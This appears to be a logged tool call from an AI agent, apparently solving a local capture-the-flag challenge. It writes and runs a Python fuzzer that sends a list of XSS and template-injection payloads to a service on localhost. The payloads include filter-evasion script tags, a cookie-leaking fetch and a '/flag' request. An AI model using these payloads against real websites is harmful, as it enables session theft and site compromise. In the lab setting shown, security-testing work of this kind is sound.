# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/fuzz.py \u003c\u003c'PYEOF'\nimport urllib.request, urllib.parse, re\n\ndef send(sentence, number='1'):\n    data = urllib.parse.urlencode({'sentence':sentence,'number':number}).encode()\n    req = urllib.request.Request('http://127.0.0.1:4567/generate', data=data, method='POST')\n    try:\n        r = urllib.request.urlopen(req, timeout=10)\n        body = r.read().decode('utf-8','replace')\n        m = re.search(r'\u003cp\u003e(.*?)\u003c/p\u003e', body, re.S)\n        return r.status, (m.group(1) if m else None), len(body)\n    except Exception as e:\n        return 'ERR', str(e)[:80], 0\n\npayloads = [\n    '\u003cimg src=x onerror=alert(1)\u003e',\n    '\u003csvg/onload=alert(1)\u003e',\n    '\u003cscript src=x\u003e\u003c/script\u003e',\n    '\u003c\u003cscript\u003ealert(1)//\u003c\u003c/script\u003e',\n    '\u003cscript \u003ealert(1)\u003c/script\u003e',\n    '\u003cScRiPt\u003ealert(1)\u003c/sCrIpT\u003e',\n    '\u003cscript\\n\u003ealert(1)\u003c/script\u003e',\n    '\u003cscript\\t\u003ealert(1)\u003c/script\u003e',\n    '\u003cscript/x\u003ealert(1)\u003c/script\u003e',\n    '\u003cscript\u003ealert(1)\u003c!--',\n    '\" onmouseover=alert(1) x=\"',\n    \"' onmouseover='alert(1)' x='\",\n    '\u003ca href=javascript:alert(1)\u003ex\u003c/a\u003e',\n    '\u003ciframe src=javascript:alert(1)\u003e',\n    '\u003cscript\u003ealert(document.cookie)\u003c/script\u003e',\n    '\u003cscript\u003efetch(\"/flag\")\u003c/script\u003e',\n    '%3Cscript%3Ealert(1)%3C/script%3E',\n    '\u0026#60;script\u0026#62;alert(1)\u0026#60;/script\u0026#62;',\n    '\u003cscr\u003cscript\u003eipt\u003ealert(1)\u003c/script\u003e',\n    '{{constructor.constructor(\"alert(1)\")()}}',\n    '#{7*7}',\n    '*7*7*',\n    'hello\\n\u003cscript\u003ealert(1)\u003c/script\u003e',\n    'hello\u003c/p\u003e\u003cscript\u003ealert(1)\u003c/script\u003e',\n    '\u003c/p\u003e\u003cscript\u003efetch(\"/?leak=\"+document.cookie)\u003c/script\u003e\u003cp\u003e',\n]\nfor p in payloads:\n    s,o,l = send(p)\n    print(repr(p)[:60], '-\u003e', s, 'len', l, '| out:', (repr(o)[:80] if o else o))\nPYEOF\npython3 /tmp/fuzz.py"},"identifier":"deep_payload_fuzz2"}
```

